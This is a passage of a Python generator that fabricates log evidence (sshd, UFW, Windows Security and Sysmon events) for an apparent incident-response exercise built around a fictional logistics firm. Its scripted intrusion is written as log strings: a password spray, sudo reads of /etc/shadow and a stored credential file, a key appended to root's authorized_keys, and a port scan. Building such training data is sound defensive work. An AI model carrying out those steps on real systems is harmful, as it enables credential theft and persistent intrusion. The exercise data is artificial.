        (eastern('08:52:31'), '/usr/bin/systemctl reload nginx', None),
        (eastern('09:03:12'), '/usr/bin/tail -n 50 /var/log/nginx/error.log', None)))
    logged_in(eastern('10:02:25'), eastern('11:40:03'), DEV_DESK, 'mokafor', 'password', mistyped=True)
    logged_in(eastern('13:05:52'), eastern('13:31:09'), ADMIN_DESK, 'tbrandt', 'publickey', sudo=(
        (eastern('13:07:20'), '/usr/bin/apt update', None),
        (eastern('13:08:02'), '/usr/bin/apt list --upgradable', None)))
    logged_in(eastern('14:15:30'), eastern('15:02:12'), DEV_DESK_2, 'lvance', 'publickey')
    logged_in(eastern('15:20:41'), eastern('16:48:27'), DEV_DESK, 'mokafor', 'password')
    logged_in(eastern('17:12:40'), eastern('17:20:05'), ADMIN_DESK, 'tbrandt', 'publickey', sudo=(
        (eastern('17:14:09'), '/usr/bin/systemctl status php8.1-fpm', None),))
    for clock in ('09:58:03', '11:31:47', '14:44:19', '16:20:55'):       # the build server deploys
        start = eastern(clock)
        logged_in(start, after(start, dice.span(31, 58)), BUILD, SPRAYED, 'publickey', terminal='unknown', sudo=(
            (after(start, dice.span(18, 27)), '/usr/bin/systemctl reload php8.1-fpm', '/srv/www/releases'),))

    # --- the internet, as every sshd on it hears it -------------------------------------------
    knockers = pool[372:440]
    for address in knockers:
        moment = after(OPENS, dice.span(0, 86000))
        for _ in range(dice.weighted((1, 2, 3, 4, 5), (30, 28, 20, 14, 8))):
            knock(moment, address, dice.pick(NOISE_NAMES), tries=dice.weighted((1, 2, 3), (70, 20, 10)))
            moment = after(moment, dice.span(1.5, 40))
    for address in pool[440:466]:
        for _ in range(dice.between(1, 3)):
            stray(after(OPENS, dice.span(0, 86000)), address)
    moment = eastern('03:10:22')
    for _ in range(7):                                                   # 42 passwords, one account
        knock(moment, BRUTE, 'root', tries=6)
        moment = after(moment, dice.span(15, 24))

    # --- the spray -------------------------------------------------------------------------
    # The same list, in the same order, once for each password. The third password is right
    # for one account, and whatever is doing this stops there.
    order = dice.shuffled(SPRAY_LIST)
    order.remove(SPRAYED)
    order.insert(17, SPRAYED)
    walk = order + order + order[:order.index(SPRAYED)]
    moment = after(STORY['ssh'], -2.1)                 # when the connection that worked was opened
    for place in range(len(walk) - 1, -1, -1):
        last_of_a_round = (place + 1) % len(order) == 0
        moment = after(moment, -(dice.span(262, 291) if last_of_a_round else dice.span(7.2, 9.8)))
        knock(moment, SPRAYER, walk[place])

    # --- what the sprayed account did, and who came back as root -----------------------------
    logged_in(STORY['ssh'], eastern('22:17:40'), SPRAYER, SPRAYED, 'password', terminal='pts/1', sudo=(
        (eastern('21:48:02'), 'list', None),
        (eastern('21:49:15'), '/usr/bin/id', None),
        (eastern('21:50:44'), '/usr/bin/cat /etc/shadow', None),
        (STORY['credentials'], '/usr/bin/cat /opt/backup/etc/fs01.cred', None),
        (STORY['key planted'], '/usr/bin/tee -a /root/.ssh/authorized_keys', None)))
    logged_in(STORY['root'], eastern('22:44:02'), OPERATOR, 'root', 'publickey', terminal='pts/2')

    # --- the firewall, in syslog -----------------------------------------------------------------
    stacks = {}

    def blocked(moment, address, port, uptime=1629000.0):
        """One packet the firewall dropped. A sender's TTL, length and window are its own."""
        if address not in stacks:
            stacks[address] = (dice.pick((40, 44, 60)), dice.pick((44, 47, 49, 52, 53, 113, 236, 241)),
                               dice.pick((1024, 14600, 29200, 65535)))
        size, ttl, window = stacks[address]
        seconds = uptime + (moment - OPENS).total_seconds()
        to_syslog(moment, f'kernel: [{seconds:.6f}] [UFW BLOCK] IN=eth0 OUT= '
                          'MAC=52:54:00:3a:9c:11:52:54:00:d2:07:fe:08:00 '
                          f'SRC={address} DST={WEB_INSIDE} LEN={size} TOS=0x00 PREC=0x00 '
                          f'TTL={ttl} ID={dice.between(1, 65535)} PROTO=TCP '
                          f'SPT={dice.between(32768, 60999)} DPT={port} WINDOW={window} RES=0x00 SYN URGP=0')

    for address in knockers[:44] + pool[330:346]:
        for _ in range(dice.between(1, 3)):
            blocked(after(OPENS, dice.span(0, 86000)), address,
                    dice.pick((23, 23, 2323, 3389, 445, 8080, 5900, 1433, 3306, 6379, 5555, 8443, 81, 21, 25)))
    moment = after(STORY['port scan'], 0.137)
    for port in (21, 23, 25, 110, 139, 445, 1433, 3306, 3389, 5432, 5900, 6379, 8080, 8443, 9200, 27017):
        blocked(moment, OPERATOR, port)
        moment = after(moment, dice.span(0.02, 0.4))

    # --- pids in the order things started, then the lines -----------------------------------
    pid = 13862
    for _, _, emit in sorted(jobs, key=lambda entry: (entry[0], entry[1])):
        pid += dice.between(4, 31)
        emit(pid)

    def written(rows):
        rows.sort(key=lambda row: row[0])
        return [f'{syslog_stamp(moment)} {WEB} {text}' for moment, text in rows]
    return written(auth), written(system)


# ---------------------------------------------------------------------------------------
# windows/security.jsonl and windows/sysmon.jsonl
# ---------------------------------------------------------------------------------------
DOMAIN_SID = 'S-1-5-21-1846392047-3920174856-728194630'
MACHINE_SID = 'S-1-5-21-3044718652-190872645-1493028477'
NO_GUID = '{00000000-0000-0000-0000-000000000000}'
SYSTEM32 = 'C:\\Windows\\System32\\'
CONHOST = SYSTEM32 + 'conhost.exe'
WINDOWS_BUILD = '10.0.20348.2849 (WinBuild.160101.0800)'
LEVELS = {'System': 'S-1-16-16384', 'High': 'S-1-16-12288', 'Medium': 'S-1-16-8192'}
ADMIN_RIGHTS = '\r\n\t\t\t'.join((
    'SeSecurityPrivilege', 'SeTakeOwnershipPrivilege', 'SeLoadDriverPrivilege', 'SeBackupPrivilege',
    'SeRestorePrivilege', 'SeDebugPrivilege', 'SeSystemEnvironmentPrivilege', 'SeImpersonatePrivilege',
    'SeDelegateSessionUserImpersonatePrivilege'))
SYSTEM_RIGHTS = '\r\n\t\t\t'.join((
    'SeAssignPrimaryTokenPrivilege', 'SeTcbPrivilege', 'SeSecurityPrivilege', 'SeTakeOwnershipPrivilege',
    'SeLoadDriverPrivilege', 'SeBackupPrivilege', 'SeRestorePrivilege', 'SeDebugPrivilege', 'SeAuditPrivilege',
    'SeSystemEnvironmentPrivilege', 'SeImpersonatePrivilege', 'SeDelegateSessionUserImpersonatePrivilege'))
# What Sysmon reads out of a program's version resource: description, original file name.
# The attacker's program has neither, which is one of the things that gives it away.
ABOUT = {
    'svchost.exe': ('Host Process for Windows Services', 'svchost.exe'),
    'services.exe': ('Services and Controller app', 'services.exe'),
    'powershell.exe': ('Windows PowerShell', 'PowerShell.EXE'),
    'cmd.exe': ('Windows Command Processor', 'Cmd.Exe'),
    'conhost.exe': ('Console Window Host', 'CONHOST.EXE'),
    'wsmprovhost.exe': ('Host process for WinRM plug-ins', 'wsmprovhost.exe'),
    'whoami.exe': ('whoami - displays logged on user information', 'whoami.exe'),
    'hostname.exe': ('Hostname APP', 'hostname.exe'),
    'net.exe': ('Net Command', 'net.exe'),
    'net1.exe': ('Net Command', 'net1.exe'),
    'ipconfig.exe': ('IP Configuration Utility', 'ipconfig.exe'),
    'quser.exe': ('Query User Utility', 'quser.exe'),
    'tasklist.exe': ('Lists the current running tasks', 'tasklist.exe'),
    'reg.exe': ('Registry Console Tool', 'reg.exe'),
    'robocopy.exe': ('Microsoft Robocopy', 'robocopy.exe'),
    'tar.exe': ('bsdtar archive tool', 'bsdtar'),
    'explorer.exe': ('Windows Explorer', 'EXPLORER.EXE'),
    'userinit.exe': ('Userinit Logon Application', 'USERINIT.EXE'),
    'taskhostw.exe': ('Host Process for Windows Tasks', 'taskhostw.exe'),
    'wmiprvse.exe': ('WMI Provider Host', 'Wmiprvse.exe'),
    'mmc.exe': ('Microsoft Management Console', 'mmc.exe'),
    'notepad.exe': ('Notepad', 'NOTEPAD.EXE'),
    'taskmgr.exe': ('Task Manager', 'Taskmgr.exe'),
    'servermanager.exe': ('Server Manager', 'ServerManager.exe'),
    'logoff.exe': ('Session Logoff Utility', 'logoff.exe'),
    'wbadmin.exe': ('Command Line Interface for Microsoft BLB Backup', 'WBADMIN.EXE'),
    'wbengine.exe': ('Microsoft Block Level Backup Engine Service EXE', 'WBENGINE.EXE'),
    'vssvc.exe': ('Microsoft Volume Shadow Copy Service', 'VSSVC.EXE'),
    'mpcmdrun.exe': ('Microsoft Malware Protection Command Line Utility', 'MpCmdRun.exe'),
    'usoclient.exe': ('UsoClient', 'UsoClient'),
    'sppsvc.exe': ('Microsoft Software Protection Platform Service', 'sppsvc.exe'),
    'defrag.exe': ('Disk Defragmenter Module', 'Defrag.EXE'),
    'dirquota.exe': ('File Server Resource Manager quota tool', 'dirquota.exe'),
    'rundll32.exe': ('Windows host process (Rundll32)', 'RUNDLL32.EXE'),
}
SHARED = {   # what people keep on the file server
    'Ops': ('dock-schedule-2027-01-08.xlsx', 'reefer-temps-wk01.csv', 'shift-roster-jan.xlsx',
            'door-assignments.xlsx',
            'yard-check-0108.docx', 'carrier-contacts.xlsx', 'temp-excursion-log.xlsx', 'inbound-appointments.xlsx'),
    'Finance': ('invoices-2027-01.xlsx', 'ar-aging-2026-12.xlsx', 'payroll-2027-01-08.xlsx', 'accruals-q4.xlsx',
                'customer-rates-2027.xlsx', 'bank-rec-2026-12.xlsx', 'budget-2027-v3.xlsx',
                'storage-billing-wk01.csv'),
    'HR': ('open-positions.docx', 'interview-notes-dock-supervisor.docx', 'onboarding-checklist.docx',
           'timeoff-requests-jan.xlsx'),
    'Dock': ('bol-48213.pdf', 'bol-48214.pdf', 'bol-48219.pdf', 'pallet-count-0108.xlsx', 'damage-report-0107.docx',
             'trailer-seals-jan.xlsx'),
}
STAFF_NAMES = ('t.brandt', 'm.okafor', 'l.vance', 'r.delgado', 'k.petrov', 'a.hale', 'j.whitlock', 'n.sorensen',
               'c.fairbanks', 'd.mbeki', 'e.castellan', 'p.oyelaran', 's.vantongeren', 'h.iwasaki', 'g.thornbury',
               'b.achterberg')
DESKS = ('WS-OPS-01', 'WS-OPS-02', 'WS-OPS-03', 'WS-OPS-04', 'WS-OPS-05', 'WS-OPS-06', 'WS-FIN-01', 'WS-FIN-02',
         'WS-FIN-03', 'WS-FIN-04', 'WS-HR-01', 'WS-HR-02', 'WS-DOCK-01', 'WS-DOCK-02', 'WS-DOCK-03', 'WS-DOCK-04')
RDP_GUESSES = ('administrator', 'administrator', 'administrator', 'admin', 'user', 'test', 'guest', 'backup',
               'scanner', 'sql', 'support', 'server', 'user1', 'adm', 'owner', 'reception')


class Account:
    def __init__(self, name, domain, sid):
        self.name, self.domain, self.sid = name, domain, sid

    @property
    def full(self):
        return f'{self.domain}\\{self.name}'


class Logon:
    """One session on DM-FS01. Its id is handed out afterwards, in the order sessions began."""

    def __init__(self, begins, who, kind, source, port, package, station, number=None):
        self.begins, self.who, self.kind, self.source, self.port = begins, who, kind, source, port
        self.package, self.station, self.id, self.guid, self.token = package, station, number, NO_GUID, NO_GUID


class Proc:
    """One process. Its pid and its Sysmon guid are handed out afterwards too."""

    def __init__(self, begins, image, line, who, logon, parent, level='System', desktop=0, pid=None):
        self.begins, self.image, self.line, self.who, self.logon = begins, image, line, who, logon
        self.parent, self.level, self.desktop, self.pid, self.guid = parent, level, desktop, pid, None


LOCAL_SYSTEM = Account('SYSTEM', 'NT AUTHORITY', 'S-1-5-18')
NETWORK_SERVICE = Account('NETWORK SERVICE', 'NT AUTHORITY', 'S-1-5-20')
LOCAL_SERVICE = Account('LOCAL SERVICE', 'NT AUTHORITY', 'S-1-5-19')
STAFF = [Account(name, DOMAIN, f'{DOMAIN_SID}-{1104 + place}') for place, name in enumerate(STAFF_NAMES)]
ADMIN = Account('adm.tbrandt', DOMAIN, f'{DOMAIN_SID}-1150')
BACKUP = Account(BORROWED, DOMAIN, f'{DOMAIN_SID}-1160')
NEWCOMER = Account(CREATED, FS, f'{MACHINE_SID}-1003')


def stamp_utc(moment):
    return moment.astimezone(UTC).strftime('%Y-%m-%dT%H:%M:%S.%f') + 'Z'


def stamp_sysmon(moment):
    there = moment.astimezone(UTC)
    return there.strftime('%Y-%m-%d %H:%M:%S.') + f'{there.microsecond // 1000:03d}'


def leaf(path):
    return path.rsplit('\\', 1)[-1]


def invented_hash(image):
    """A SHA-256 for a program that was never hashed: the same one each time it is asked."""
    return hashlib.sha256(('dunmarrow evidence ' + image.lower()).encode()).hexdigest().upper()


class FileServer:
    """DM-FS01 for a day: who logged on, what ran, what Sysmon saw of it."""

    def __init__(self, dice, pool):
        self.dice, self.pool = dice, pool
        self.security, self.sysmon, self.logons, self.procs = [], [], [], []
        boot = dt.datetime(2026, 12, 20, 9, 14, 30, tzinfo=UTC)
        self.as_system = Logon(boot, LOCAL_SYSTEM, 0, '-', '-', 'Negotiate', '-', '0x3e7')
        self.as_network = Logon(boot, NETWORK_SERVICE, 5, '-', '-', 'Negotiate', '-', '0x3e4')
        self.as_local = Logon(boot, LOCAL_SERVICE, 5, '-', '-', 'Negotiate', '-', '0x3e5')

        def standing(seconds, pid, image, line, who=LOCAL_SYSTEM, logon=None, parent=None):
            proc = Proc(after(boot, seconds), image, line, who, logon or self.as_system, parent, pid=pid)
            self.procs.append(proc)
            return proc
        self.kernel = standing(0, 4, 'System', '-')
        wininit = standing(9, 548, SYSTEM32 + 'wininit.exe', 'wininit.exe', parent=self.kernel)
        self.services = standing(10, 668, SYSTEM32 + 'services.exe', 'C:\\Windows\\system32\\services.exe',
                                 parent=wininit)
        self.lsass = standing(10, 688, SYSTEM32 + 'lsass.exe', 'C:\\Windows\\system32\\lsass.exe', parent=wininit)
        host = SYSTEM32 + 'svchost.exe'
        self.dcom = standing(12, 884, host, 'C:\\Windows\\system32\\svchost.exe -k DcomLaunch -p',
                             parent=self.services)
        self.remote = standing(14, 1052, host, 'C:\\Windows\\System32\\svchost.exe -k termsvcs -s TermService',
                               NETWORK_SERVICE, self.as_network, self.services)
        self.clock = standing(14, 1096, host, 'C:\\Windows\\system32\\svchost.exe -k LocalService -s W32Time',
                              LOCAL_SERVICE, self.as_local, self.services)
        self.schedule = standing(15, 1228, host, 'C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s Schedule',
                                 parent=self.services)
        self.updates = standing(16, 1340, host, 'C:\\Windows\\system32\\svchost.exe -k netsvcs -p -s wuauserv',
                                parent=self.services)
        self.standing = list(self.procs)

    # --- the Security log --------------------------------------------------------------
    def secure(self, moment, number, data):
        self.security.append((moment, len(self.security), number, data))

    def logon(self, moment, who, kind, source='-', port='-', package='Kerberos', station='-', special=False):
        entry = Logon(moment, who, kind, source, port, package, station)
        if package == 'Kerberos':
            entry.guid = self.dice.guid()
        self.logons.append(entry)

        def data():
            by_machine = kind in (2, 4, 5, 10)
            caller = {10: self.remote, 4: self.schedule, 5: self.services}.get(kind)
            return {
                'SubjectUserSid': 'S-1-5-18' if by_machine else 'S-1-0-0',
                'SubjectUserName': FS + '$' if by_machine else '-',
                'SubjectDomainName': DOMAIN if by_machine else '-',
                'SubjectLogonId': '0x3e7' if by_machine else '0x0',
                'TargetUserSid': who.sid, 'TargetUserName': who.name, 'TargetDomainName': who.domain,
                'TargetLogonId': entry.id, 'LogonType': kind,
                'LogonProcessName': {'Kerberos': 'Kerberos', 'NTLM': 'NtLmSsp '}.get(
                    package, 'User32 ' if kind == 10 else 'Advapi  '),
                'AuthenticationPackageName': package, 'WorkstationName': station, 'LogonGuid': entry.guid,
                'TransmittedServices': '-', 'LmPackageName': 'NTLM V2' if package == 'NTLM' else '-',
                'KeyLength': 128 if package == 'NTLM' else 0,
                'ProcessId': f'0x{caller.pid:x}' if caller else '0x0',
                'ProcessName': caller.image if caller else '-',
                'IpAddress': source, 'IpPort': port, 'ImpersonationLevel': '%%1833',
                'ElevatedToken': '%%1842' if special else '%%1843'}
        self.secure(moment, 4624, data)
        if special:
            self.secure(after(moment, 0.0004), 4672, lambda: {
                'SubjectUserSid': who.sid, 'SubjectUserName': who.name, 'SubjectDomainName': who.domain,
                'SubjectLogonId': entry.id,
                'PrivilegeList': SYSTEM_RIGHTS if who is LOCAL_SYSTEM else ADMIN_RIGHTS})
        return entry

    def logoff(self, entry, moment):
        self.secure(moment, 4634, lambda: {
            'TargetUserSid': entry.who.sid, 'TargetUserName': entry.who.name,
            'TargetDomainName': entry.who.domain, 'TargetLogonId': entry.id, 'LogonType': entry.kind})

    def refused(self, moment, name, domain, source, station, exists):
        port = str(self.dice.between(1025, 65535))
        self.secure(moment, 4625, lambda: {
            'SubjectUserSid': 'S-1-0-0', 'SubjectUserName': '-', 'SubjectDomainName': '-', 'SubjectLogonId': '0x0',
            'TargetUserSid': 'S-1-0-0', 'TargetUserName': name, 'TargetDomainName': domain,
            'Status': '0xc000006d', 'FailureReason': '%%2313',
            'SubStatus': '0xc000006a' if exists else '0xc0000064', 'LogonType': 3,
            'LogonProcessName': 'NtLmSsp ', 'AuthenticationPackageName': 'NTLM', 'WorkstationName': station,
            'TransmittedServices': '-', 'LmPackageName': '-', 'KeyLength': 0, 'ProcessId': '0x0',
            'ProcessName': '-', 'IpAddress': source, 'IpPort': port})

    def account_event(self, moment, number, by, session, extra=None):
        """4720, 4722, 4724, 4738: somebody did something to the new local account."""
        def data():
            fields = {'TargetUserName': NEWCOMER.name, 'TargetDomainName': FS, 'TargetSid': NEWCOMER.sid,
                      'SubjectUserSid': by.sid, 'SubjectUserName': by.name, 'SubjectDomainName': by.domain,
                      'SubjectLogonId': session.id}
            fields.update(extra or {})
            return fields
        self.secure(moment, number, data)

    def joined(self, moment, group, group_sid, by, session):
        """4732. The member is a SID and nothing else; TargetUserName is the group."""
        self.secure(moment, 4732, lambda: {
            'MemberName': '-', 'MemberSid': NEWCOMER.sid, 'TargetUserName': group, 'TargetDomainName': 'Builtin',
            'TargetSid': group_sid, 'SubjectUserSid': by.sid, 'SubjectUserName': by.name,
            'SubjectDomainName': by.domain, 'SubjectLogonId': session.id, 'PrivilegeList': '-'})

    # --- processes: one 4688 and one Sysmon event 1 each ---------------------------------
    def start(self, moment, image, line, who, session, parent, level='System', desktop=0):
        proc = Proc(moment, image, line, who, session, parent, level, desktop)
        self.procs.append(proc)

        def subject(owner, own_session):
            if owner in (LOCAL_SYSTEM, NETWORK_SERVICE):
                return owner.sid, FS + '$', DOMAIN, own_session.id
            return owner.sid, owner.name, owner.domain, own_session.id

        def security():
            # The subject of a 4688 is whoever asked for the process. When a service starts
            # one for somebody else - as WinRM's host is started - the somebody is the target.
            other = parent.who is not who
            sid, name, domain, number = subject(parent.who if other else who, parent.logon if other else session)
            return {
                'SubjectUserSid': sid, 'SubjectUserName': name, 'SubjectDomainName': domain, 'SubjectLogonId': number,
                'NewProcessId': f'0x{proc.pid:x}', 'NewProcessName': image,
                'TokenElevationType': '%%1937' if level == 'High' and desktop else '%%1936',
                'ProcessId': f'0x{parent.pid:x}', 'CommandLine': line,
                'TargetUserSid': who.sid if other else 'S-1-0-0', 'TargetUserName': who.name if other else '-',
                'TargetDomainName': who.domain if other else '-', 'TargetLogonId': session.id if other else '0x0',
                'ParentProcessName': parent.image, 'MandatoryLabel': LEVELS[level]}

        def sysmon():
            about, original = ABOUT.get(leaf(image).lower(), ('-', '-'))
            return {
                'RuleName': '-', 'UtcTime': stamp_sysmon(moment), 'ProcessGuid': proc.guid, 'ProcessId': proc.pid,
                'Image': image, 'FileVersion': WINDOWS_BUILD if about != '-' else '-', 'Description': about,
                'OriginalFileName': original, 'CommandLine': line,
                'CurrentDirectory': 'C:\\Windows\\system32\\' if not desktop else f'C:\\Users\\{who.name}\\',
                'User': who.full, 'LogonGuid': session.token, 'LogonId': session.id, 'TerminalSessionId': desktop,
                'IntegrityLevel': level,
                'Hashes': 'SHA256=' + invented_hash(image),
                'ParentProcessGuid': parent.guid, 'ParentProcessId': parent.pid, 'ParentImage': parent.image,
                'ParentCommandLine': parent.line, 'ParentUser': parent.who.full}
        self.secure(moment, 4688, security)
        self.watch(moment, 1, sysmon)
        return proc

    def console(self, proc):
        """The console window every command-line program is given."""
        return self.start(after(proc.begins, 0.021), CONHOST,
                          '\\??\\C:\\Windows\\system32\\conhost.exe 0xffffffff -ForceV1',
                          proc.who, proc.logon, proc, proc.level, proc.desktop)

    def net(self, moment, arguments, who, session, parent, level='High', desktop=0):
        """net.exe hands every job to net1.exe, so one command is two processes."""
        first = self.start(moment, SYSTEM32 + 'net.exe', f'"C:\\Windows\\system32\\net.exe" {arguments}', who,
                           session, parent, level, desktop)
        self.start(after(moment, 0.036), SYSTEM32 + 'net1.exe', f'C:\\Windows\\system32\\net1 {arguments}', who,
                   session, first, level, desktop)
        return first

    # --- the Sysmon log ------------------------------------------------------------------
    def watch(self, moment, number, data):
        self.sysmon.append((moment, len(self.sysmon), number, data))

    def traffic(self, moment, proc, there, port, name='-', inbound=False, protocol='tcp'):
        """Event 3. `there` is the far end; Initiated says which end began it."""
        ephemeral = self.dice.between(49152, 65535)
        here = (FS_INSIDE, ephemeral) if not inbound else (there, self.dice.between(32768, 65535))
        far = (there, port) if not inbound else (FS_INSIDE, port)
        self.watch(moment, 3, lambda: {
            'RuleName': '-', 'UtcTime': stamp_sysmon(moment), 'ProcessGuid': proc.guid, 'ProcessId': proc.pid,
            'Image': proc.image, 'User': proc.who.full, 'Protocol': protocol, 'Initiated': not inbound,
            'SourceIsIpv6': False, 'SourceIp': here[0], 'SourceHostname': '-', 'SourcePort': here[1],
            'SourcePortName': '-', 'DestinationIsIpv6': False, 'DestinationIp': far[0],
            'DestinationHostname': name, 'DestinationPort': far[1], 'DestinationPortName': '-'})

    def wrote(self, moment, proc, path):
        self.watch(moment, 11, lambda: {
            'RuleName': '-', 'UtcTime': stamp_sysmon(moment), 'ProcessGuid': proc.guid, 'ProcessId': proc.pid,
            'Image': proc.image, 'TargetFilename': path, 'CreationUtcTime': stamp_sysmon(moment),
            'User': proc.who.full})

    def set_value(self, moment, proc, key, details):
        self.watch(moment, 13, lambda: {
            'RuleName': '-', 'EventType': 'SetValue', 'UtcTime': stamp_sysmon(moment), 'ProcessGuid': proc.guid,
            'ProcessId': proc.pid, 'Image': proc.image, 'TargetObject': key, 'Details': details,
            'User': proc.who.full})

    # --- an ordinary day ---------------------------------------------------------------------
    def ordinary_day(self):
        dice, system, ps_test = self.dice, self.as_system, 'abcdefghijklmnopqrstuvwxyz012345'
        clock = lambda hours: after(OPENS, hours * 3600 + dice.span(0.001, 0.999))        # noqa: E731

        # People open their shares from their desks all day. Every reconnect is a logon.
        for place, (person, desk) in enumerate(zip(STAFF, DESKS)):
            address = f'10.20.2.{11 + place}'
            machine = Account(desk + '$', DOMAIN, f'{DOMAIN_SID}-{2104 + place}')
            moment, leaves = clock(dice.span(7.3, 8.7)), clock(dice.span(16.2, 17.8))
            while moment < leaves:
                who = machine if dice.chance(0.2) else person
                entry = self.logon(moment, who, 3, address, str(dice.between(49152, 65535)))
                self.logoff(entry, after(moment, dice.span(8, 840)))
                if who is person and dice.chance(0.3):
                    share = dice.pick(('Ops', 'Ops', 'Finance', 'HR', 'Dock', 'Dock'))
                    name = dice.pick(SHARED[share])
                    self.wrote(after(moment, dice.span(3, 300)), self.kernel,
                               f'D:\\Shares\\{share}\\' + ('~$' + name if dice.chance(0.25) else name))
                moment = after(moment, dice.span(400, 2700))
        for person, address in ((STAFF[3], '10.20.2.14'), (STAFF[8], '10.20.2.19'), (STAFF[8], '10.20.2.19'),
                                (STAFF[12], '10.20.2.23'), (STAFF[1], '10.20.2.12'), (STAFF[14], '10.20.2.25')):
            desk = DESKS[int(address.split('.')[-1]) - 11]
            self.refused(clock(dice.span(7.5, 17)), person.name, DOMAIN, address, desk, True)

        # Services start and stop; each start is a type 5 logon as the machine itself.
        for _ in range(26):
            moment = clock(dice.span(0, 23.9))
            entry = Logon(moment, LOCAL_SYSTEM, 5, '-', '-', 'Negotiate', '-', '0x3e7')
            self.secure(moment, 4624, lambda entry=entry: {
                'SubjectUserSid': 'S-1-5-18', 'SubjectUserName': FS + '$', 'SubjectDomainName': DOMAIN,
                'SubjectLogonId': '0x3e7', 'TargetUserSid': 'S-1-5-18', 'TargetUserName': 'SYSTEM',
                'TargetDomainName': 'NT AUTHORITY', 'TargetLogonId': '0x3e7', 'LogonType': 5,
                'LogonProcessName': 'Advapi  ', 'AuthenticationPackageName': 'Negotiate', 'WorkstationName': '-',
                'LogonGuid': NO_GUID, 'TransmittedServices': '-', 'LmPackageName': '-', 'KeyLength': 0,
                'ProcessId': f'0x{self.services.pid:x}', 'ProcessName': self.services.image, 'IpAddress': '-',
                'IpPort': '-', 'ImpersonationLevel': '%%1833', 'ElevatedToken': '%%1842'})
            self.secure(after(moment, 0.0003), 4672, lambda: {
                'SubjectUserSid': 'S-1-5-18', 'SubjectUserName': 'SYSTEM', 'SubjectDomainName': 'NT AUTHORITY',
                'SubjectLogonId': '0x3e7', 'PrivilegeList': SYSTEM_RIGHTS})
            service = dice.pick(('BITS', 'UsoSvc', 'wuauserv', 'WaaSMedicSvc', 'TrustedInstaller', 'DsmSvc'))
            if service == 'TrustedInstaller':
                self.start(after(moment, 0.1), 'C:\\Windows\\servicing\\TrustedInstaller.exe',
                           'C:\\Windows\\servicing\\TrustedInstaller.exe', LOCAL_SYSTEM, system, self.services)
            else:
                self.start(after(moment, 0.1), SYSTEM32 + 'svchost.exe',
                           f'C:\\Windows\\System32\\svchost.exe -k netsvcs -p -s {service}', LOCAL_SYSTEM, system,
                           self.services)
            self.set_value(after(moment, 0.2), self.services,
                           f'HKLM\\System\\CurrentControlSet\\Services\\{service}\\Start',
                           'DWORD (0x00000003)')

        # The scheduler. The hourly job is PowerShell run the honest way: a script, by name.
        for hour in range(24):
            moment = clock(hour + dice.span(0.0002, 0.0008))
            rotate = self.start(moment, POWERSHELL, POWERSHELL + ' -NoProfile -ExecutionPolicy Bypass -File '
                                'C:\\Scripts\\Rotate-ShareLogs.ps1', LOCAL_SYSTEM, system, self.schedule)
            self.console(rotate)
            self.wrote(after(moment, 0.7), rotate, 'C:\\Windows\\Temp\\__PSScriptPolicyTest_'
                       + dice.words(ps_test, 8) + '.' + dice.words(ps_test, 3) + '.ps1')
            day = after(moment, 0).astimezone(UTC)
            self.wrote(after(moment, 2.3), rotate, f'D:\\Shares\\_logs\\share-access-{day:%Y%m%d}-{day:%H}00.log')
            self.set_value(after(moment, 0.01), self.schedule,
                           'HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Schedule\\TaskCache\\Tasks\\'
                           '{6B1D4E0A-52C7-4F1B-9A3E-0D5C2F7B8E11}\\DynamicInfo', 'Binary Data')
            self.traffic(clock(hour + dice.span(0.1, 0.9)), self.clock, DC, 123, protocol='udp')
        tasks = (('taskhostw.exe', 'taskhostw.exe Install $(Arg0)'), ('taskhostw.exe', 'taskhostw.exe KEYROAMING'),
                 ('taskhostw.exe', 'taskhostw.exe -RegisterDevice -ProtectionStateChanged -FreeNetworkOnly'),
                 ('usoclient.exe', 'C:\\Windows\\system32\\usoclient.exe StartScan'),
                 ('rundll32.exe', 'C:\\Windows\\system32\\rundll32.exe C:\\Windows\\system32\\pla.dll,PlaHost '
                                  '"Server Manager Performance Monitor" "$(Arg0)"'))
        for _ in range(22):
            name, line = dice.pick(tasks)
            self.start(clock(dice.span(0, 23.9)), SYSTEM32 + name, line, LOCAL_SYSTEM, system, self.schedule)
        for _ in range(12):
            self.start(clock(dice.span(0, 23.9)), SYSTEM32 + 'wbem\\WmiPrvSE.exe',
                       'C:\\Windows\\system32\\wbem\\wmiprvse.exe -secured -Embedding', NETWORK_SERVICE,
                       self.as_network, self.dcom)
        for _ in range(3):
            self.start(clock(dice.span(0, 23.9)), SYSTEM32 + 'sppsvc.exe', 'C:\\Windows\\system32\\sppsvc.exe',
                       NETWORK_SERVICE, self.as_network, self.services)
        defender = 'C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.26110.5-0\\MpCmdRun.exe'
        for hours in (1.4, 5.4, 9.4, 13.4, 17.4, 21.4):
            update = self.start(clock(hours + dice.span(0, 0.05)), defender,
                                f'"{defender}" SignatureUpdate -ScheduleJob -RestrictPrivileges', LOCAL_SYSTEM,
                                system, self.schedule)
            self.console(update)
            self.traffic(after(update.begins, 1.2), update, WSUS, 8530)
        tidy = self.start(clock(3.0003), SYSTEM32 + 'defrag.exe', 'C:\\Windows\\system32\\defrag.exe -c -h -k -g -$',
                          LOCAL_SYSTEM, system, self.schedule)
        self.console(tidy)
        for hours in (2.2, 8.9, 14.1, 20.6):
            self.traffic(clock(hours), self.updates, WSUS, 8530)
            self.set_value(clock(hours + 0.01), self.updates, 'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\'
                           'WindowsUpdate\\Auto Update\\Results\\Detect\\LastSuccessTime',
                           f'{clock(hours).astimezone(UTC):%Y-%m-%d %H:%M:%S}')
        for _ in range(58):
            self.traffic(clock(dice.span(0, 23.9)), self.lsass, DC, dice.pick((88, 88, 389)))

        # 0130 on web01: the nightly backup job pushes the site to the file server, with the
        # password it keeps in a file. This is why that password was there to be read.
        push = eastern('01:30:03.218')
        entry = self.logon(push, BACKUP, 3, WEB_INSIDE, str(dice.between(32768, 60999)), 'NTLM', 'WEB01',
                           special=True)
        self.logoff(entry, after(push, 104.6))
        for name in ('www-2027-01-08.tar.gz', 'portal-db-2027-01-08.sql.gz'):
            self.wrote(after(push, dice.span(4, 90)), self.kernel, 'D:\\Shares\\Backups\\web01\\' + name)

        # 0600 UTC: the file server's own backup, a scheduled task that runs as svc-backup.
        nightly = clock(1.0001)
        batch = self.logon(nightly, BACKUP, 4, special=True, package='Negotiate', station=FS)
        job = self.start(after(nightly, 0.4), SYSTEM32 + 'wbadmin.exe',
                         'C:\\Windows\\system32\\wbadmin.exe start backup -backupTarget:E: -include:D:\\Shares -quiet',
                         BACKUP, batch, self.schedule, 'High')
